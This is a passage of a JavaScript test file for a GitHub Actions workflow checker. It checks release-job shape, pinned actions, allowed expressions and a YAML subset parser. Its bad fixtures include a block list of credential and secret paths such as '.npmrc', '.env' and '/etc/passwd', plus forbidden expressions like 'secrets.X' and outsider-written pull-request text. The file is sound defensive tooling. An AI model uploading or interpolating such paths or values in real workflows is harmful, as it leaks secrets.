    const text = release(`          ${STAGE}\n`, `          ${line}\n          ${STAGE}\n`);
    assert.deepEqual(rules('release.yml', text, { releaseShape: shapeOf(parseYaml(text)) }), ['publish-job'], what);
  }
  // A local action or a reusable workflow, in any job of the release, likewise.
  for (const [rule, text] of /** @type {[string, string][]} */ ([
    ['pinned-uses', release(PUBLISH_DOWNLOAD, `      - uses: ./.github/actions/stage\n\n${PUBLISH_DOWNLOAD}`)],
    ['pinned-uses', release(PUBLISH_DOWNLOAD, `      - uses: ./\n\n${PUBLISH_DOWNLOAD}`)],
    ['reusable-workflow', `${RELEASE}\n  other:\n    uses: ./.github/workflows/stage.yml\n`],
    ['reusable-workflow', `${RELEASE}\n  other:\n    uses: ${pin('actions/checkout').replace('@', '/.github/workflows/x.yml@')}\n`],
  ])) {
    assert.ok(rules('release.yml', text, { releaseShape: shapeOf(parseYaml(text)) }).includes(rule), `${rule}: ${text.slice(-200)}`);
  }
  assert.deepEqual(checkWorkflow('release.yml', RELEASE, { releaseShape: shapeOf(parseYaml(RELEASE)) }), []);
});

test('the release shape covers every script, action and value', () => {
  const shape = JSON.stringify(shapeOf(parseYaml(RELEASE)));
  for (const script of scriptHashes(RELEASE)) assert.ok(shape.includes(`sha256:${script.sha256}`), script.step);
  for (const m of RELEASE.matchAll(/uses: (\S+@[0-9a-f]{40}) # (v[0-9.]+)/g)) assert.ok(shape.includes(`${m[1]} # ${m[2]}`), m[1]);
  assert.ok(!shape.includes('Stage on npm'), 'names are left out');
  // Nothing in the release workflow names the package: its name comes from package.json alone.
  const name = JSON.parse(readFileSync(join(dirname(here), 'package.json'), 'utf8')).name;
  assert.ok(!RELEASE.includes(name), `release.yml mentions ${name}`);
});

test('the env-dump lint leaves ordinary commands alone', () => {
  for (const script of ['set -euo pipefail', 'npm ci --ignore-scripts', 'env A=1 B=2 node x.js', 'export A=1', 'export "$(x y)"', 'declare -r A=1', 'tar -xzf a.tgz -C x', 'bash scripts/x.sh -x', 'git config set a b', 'if [ -f x ]; then echo y; fi',
    'shopt -s nullglob dotglob', 'for r in $RESULTS; do echo "$r"; done', 'node -p \'process.env.HOME\'', 'echo "${#files[@]}"']) {
    assert.equal(dumpProblem(script), undefined, script);
  }
});

test('expressions: what is allowed and what is not', () => {
  for (const ok of [' github.ref ', " github.event_name == 'pull_request' ", ' matrix.node ', " join(needs.*.result, ' ') ", ' steps.pack.outputs.sha256 ', ' needs.build.outputs.sha256 ',
    ' runner.temp ', ' always() ', ' !cancelled() && success() ', " contains(github.ref, 'secrets.') ", " fromJSON('[1, 2]')[0] ", ' github.event.pull_request.number || github.ref ', ' true && null ', ' github.token ']) {
    assert.deepEqual(inspectExpression(ok).problems, [], ok);
  }
  for (const bad of [' secrets.X ', ' Secrets.X ', ' vars.X ', ' env.X ', ' inputs.x ', ' job.status ', ' strategy.job-index ', ' github ', ' toJSON(github) ', ' toJson(matrix) ', ' TOJSON(needs) ',
    " github['token'] ", ' github.* ', ' github.event.* ', ' GITHUB.token ', ' github.TOKEN ', ' github . Token ', ' runner.debug ', ' runner.* ', " hashFiles('x') ", ' Always() ',
    " matrix['node'] ", " 'unterminated ", ' 0x1F ', " needs.*.outputs['x'] ",
    // Everything of `github` that is not on the list, and above all text an outsider writes.
    ' github.event.pull_request.title ', ' github.event.pull_request.body ', ' github.head_ref ', ' github.base_ref ', ' github.event.pull_request.head.ref ', ' github.event.head_commit.message ', ' github.event.comment.body ',
    ' github.actor ', ' github.workspace ', ' github.sha ', ' github.repository ', ' github.ref_name ', ' github.event.pull_request.head.repo.full_name ', ' github.event.pull_request.user.login ', ' github.event ',
    ' github.event.pull_request ', ' github.event.pull_request.number.x ', ' github.ref.x ', ' github.token.x ']) {
    assert.notDeepEqual(inspectExpression(bad).problems, [], bad);
  }
  assert.equal(inspectExpression(' github.token ').token, true);
  assert.equal(inspectExpression(' github . token ').token, true);
  assert.equal(inspectExpression(" format('{0}', github.token) ").token, true);
  assert.equal(inspectExpression(" contains(github.ref, 'github.token') ").token, false);
});

test('artifact paths: what is allowed and what is not', () => {
  for (const ok of ['scorecard.sarif', 'reports/summary.txt', 'release-artifact/*.tgz', 'release-artifact/pkg-*.tgz', 'a/b/c.tar.gz', 'bench/results.json']) assert.equal(artifactPathProblem(ok), undefined, ok);
  for (const bad of ['.', '..', '*', '**', '?*', '*.tgz', 'a/**', 'a/*', 'a/*/b.txt', 'a/b*c*.txt', 'a/[x]*.txt', 'a/{b,c}.txt', '.npmrc', 'a/.npmrc', 'a/npmrc', '.env', '~/x', '/etc/passwd', 'a/../b', '$HOME/x', '${{ github.workspace }}', 'a b', '']) {
    assert.notEqual(artifactPathProblem(bad), undefined, bad);
  }
});

test('the parser reads the subset it claims to', () => {
  const plain = (n) => (n.type === 'map' ? Object.fromEntries(n.entries.map((e) => [e.key, plain(e.value)])) : n.type === 'seq' ? n.items.map(plain) : n.value);
  const doc = plain(parseYaml([
    'a: 1 # one',
    "b: 'it''s'",
    'c: "x # not a comment\\n"',
    'd: [p, \'q, r\', "s"] # list',
    'e: {}',
    'f: []',
    'g:',
    'h:',
    '- 1',
    '- k: v',
    '  l:',
    '    - m',
    'i: |',
    '  line 1',
    '',
    '    line 3 # kept',
    'j: |-',
    '  stripped',
    'k: ${{ a[0] == \'x\' && b || c }}',
    "l: ['${{ x }}', z]",
    'm: a#b',
  ].join('\n')));
  assert.deepEqual(doc, {
    a: '1', b: "it's", c: 'x # not a comment\n', d: ['p', 'q, r', 's'], e: {}, f: [], g: null,
    h: ['1', { k: 'v', l: ['m'] }], i: 'line 1\n\n  line 3 # kept', j: 'stripped',
    k: "${{ a[0] == 'x' && b || c }}", l: ['${{ x }}', 'z'], m: 'a#b',
  });
  const a = parseYaml('a: 1 # one');
  assert.equal(a.type === 'map' && a.entries[0]?.value.type === 'scalar' && a.entries[0].value.comment, 'one');
  for (const bad of ['a: &x 1', 'a: *x', 'a: !!str 1', 'a: {b: 1}', 'a: [1, [2]]', 'a: [${{ x }}]', 'a: [b: c]', '? a\n: b', 'a: 1\n b: 2', 'a:\n\t- 1', 'a: "unterminated', 'a: b: c', '- a\nb: 1',
    'a: |2\n  x', 'a: >\n  x', 'a: >-\n  x', 'a: "\\t"', 'a: "\\u0041"', 'a: 1\nA: 2', 'a:b', 'a : b', '"a": b', 'a: 1\u00a0# x', 'a: 1 # x\u0085b: 2', 'a: 1 # x\u2028b: 2', 'a: b\r\n', '']) {
    assert.throws(() => parseYaml(bad), YamlSubsetError, JSON.stringify(bad));
  }
});

test('every rule the checker can report has a bad fixture here', () => {
  const source = readFileSync(join(here, 'check-workflows.mjs'), 'utf8');
  const defined = new Set([...source.matchAll(/\brule: '([a-z-]+)'|\breport\([^,']+, (?:[^,']+, )?'([a-z-]+)'/g)].map((m) => m[1] ?? m[2]));
  const covered = new Set([...BAD.map(([, rule]) => rule), ...REPOSITORY_BAD.map(([, rule]) => rule), 'workflow-files']);
  assert.deepEqual([...defined].sort(), [...covered].sort());
});

test('the directory check refuses stray files, local actions, unknown workflows and an empty directory', () => {
  const temp = mkdtempSync(join(tmpdir(), 'check-workflows-'));
  try {
    const dir = join(temp, '.github', 'workflows');
    mkdirSync(dir, { recursive: true });
    assert.deepEqual(checkDirectory(dir).findings.map((f) => f.rule), ['workflow-files'], 'empty directory');
    assert.deepEqual(checkDirectory(join(temp, 'missing')).findings.map((f) => f.rule), ['workflow-files'], 'missing directory');
    writeFileSync(join(dir, 'ci.yml'), CI);
    writeFileSync(join(dir, 'release.yml'), RELEASE);
    assert.deepEqual(checkDirectory(dir), { files: ['ci.yml', 'release.yml'], findings: [] });
    writeFileSync(join(dir, 'sneaky.yaml'), CI.replace('permissions: {}', 'permissions: write-all'));
    assert.deepEqual(checkDirectory(dir).findings.map((f) => f.rule), ['workflow-files'], 'a .yaml file is not silently skipped');
    rmSync(join(dir, 'sneaky.yaml'));
    // A workflow file the checker has no entry for is a finding even when its content is the good fixture's, and so are its triggers.
    writeFileSync(join(dir, 'extra.yml'), CI);
    assert.deepEqual([...new Set(checkDirectory(dir).findings.map((f) => f.rule))].sort(), ['trigger', 'workflow-files'], 'an unknown workflow file');
    rmSync(join(dir, 'extra.yml'));
    mkdirSync(join(temp, '.github', 'actions', 'setup'), { recursive: true });
    assert.deepEqual(checkDirectory(dir).findings.map((f) => f.rule), ['workflow-files'], 'local actions');
  } finally {
    rmSync(temp, { recursive: true, force: true });
  }
});

test("this repository has no findings, and every known workflow exists", () => {
  const { files, findings } = checkRepository(dirname(here));
  assert.deepEqual(findings, []);
  assert.deepEqual(files, Object.keys(WORKFLOWS).sort());
  assert.deepEqual(checkDirectory(workflows).findings, []);
});

test("this repository's release workflow is the one place with id-token: write, and it only stages", () => {
  const holders = checkDirectory(workflows).files.filter((file) => /^\s*id-token:\s*write\b/im.test(readFileSync(join(workflows, file), 'utf8')));
  assert.deepEqual(holders, ['release.yml']);
  const publish = RELEASE.slice(PUBLISH_AT);
  assert.deepEqual(publish.split('\n').map((line) => line.trim()).filter((line) => line.startsWith('npm ')), [STAGE]);
  assert.ok(!/npm publish/.test(RELEASE.replace(/npm stage publish/g, '')), 'no direct npm publish anywhere in release.yml');
});

test('the policy tables are consistent', () => {
  for (const name of Object.keys(ACTIONS)) assert.equal(name, name.toLowerCase());
  for (const name of ENV_NAMES) assert.match(name, /^[A-Z][A-Z0-9_]*$/);
  // Every pinned job exists, still holds something, and has exactly the committed digest.
  for (const [pin, digest] of Object.entries(PINNED_JOBS)) {
    const [file, job] = pin.split('#');
    assert.match(digest, /^[0-9a-f]{64}$/);
    assert.ok(Object.hasOwn(WORKFLOWS, file ?? ''), pin);
    assert.equal(jobDigest(parseYaml(readFileSync(join(workflows, file ?? ''), 'utf8')), job ?? ''), digest, pin);
  }
  // The exact Node pins are the ones release.yml uses.
  for (const version of NODE_PINS) assert.ok(RELEASE.includes(`node-version: ${version}\n`), version);
  // Every guard job is pinned, and every toolchain has digests of the right form.
  for (const guard of GUARD_JOBS) assert.ok(Object.hasOwn(PINNED_JOBS, guard), guard);
  for (const [version, pins] of Object.entries(TOOLCHAINS)) {
    assert.match(version, /^[0-9]+\.[0-9]+\.[0-9]+$/);
    assert.match(pins.npm, /^[0-9]+\.[0-9]+\.[0-9]+$/);
    assert.match(pins.nodeSha256, /^[0-9a-f]{64}$/);
    assert.match(pins.npmSha256, /^[0-9a-f]{64}$/);
    assert.deepEqual(Object.keys(toolchainEnv(version)), ['EXPECTED_NODE', 'EXPECTED_NPM', 'EXPECTED_NODE_SHA256', 'EXPECTED_NPM_SHA256']);
    for (const name of Object.keys(toolchainEnv(version))) assert.ok(ENV_NAMES.has(name), name);
  }
  // The table of action commits: lower-case repositories that are on the action list, versions, full commits;
  // every action the workflows use is at a commit in it, and the table lists nothing the workflows do not use.
  const used = new Set();
  for (const file of Object.keys(WORKFLOWS)) {
    for (const m of readFileSync(join(workflows, file), 'utf8').matchAll(/uses: ([^@\s]+)@([0-9a-f]{40}) # (\S+)/g)) {
      const repository = (m[1] ?? '').split('/').slice(0, 2).join('/');
      assert.equal(ACTION_COMMITS[repository]?.[m[3] ?? ''], m[2], `${file}: ${m[0]}`);
      used.add(`${repository} ${m[3]}`);
    }
  }
  for (const [repository, versions] of Object.entries(ACTION_COMMITS)) {
    assert.equal(repository, repository.toLowerCase());
    assert.ok(Object.keys(ACTIONS).some((action) => action === repository || action.startsWith(`${repository}/`)), repository);
    for (const [version, commit] of Object.entries(versions)) {
      assert.match(version, /^v[0-9]+\.[0-9]+\.[0-9]+$/);
      assert.match(commit, /^[0-9a-f]{40}$/);
      assert.ok(used.has(`${repository} ${version}`), `${repository} ${version} is in the table and in no workflow`);
    }
  }
  // The files allowed under .github/ are the workflows the checker knows, and two more.
  assert.deepEqual([...GITHUB_FILES].sort(), ['.github/CODEOWNERS', '.github/dependabot.yml', ...Object.keys(WORKFLOWS).map((name) => `.github/workflows/${name}`)].sort());
  for (const name of LINTER_CONFIGS) assert.equal(name, name.toLowerCase());
  assert.deepEqual(checkDependabot('dependabot.yml', REAL_DEPENDABOT), []);
  assert.equal(DEPENDABOT.updates.length, 2);
  // The committed .gitattributes is the one the checker expects (a git archive of this repository has no .git to list from).
  assert.deepEqual(readFileSync(join(dirname(here), '.gitattributes'), 'utf8').split('\n').map((line) => line.trim()).filter((line) => line !== '' && !line.startsWith('#')), GIT_ATTRIBUTES);
});
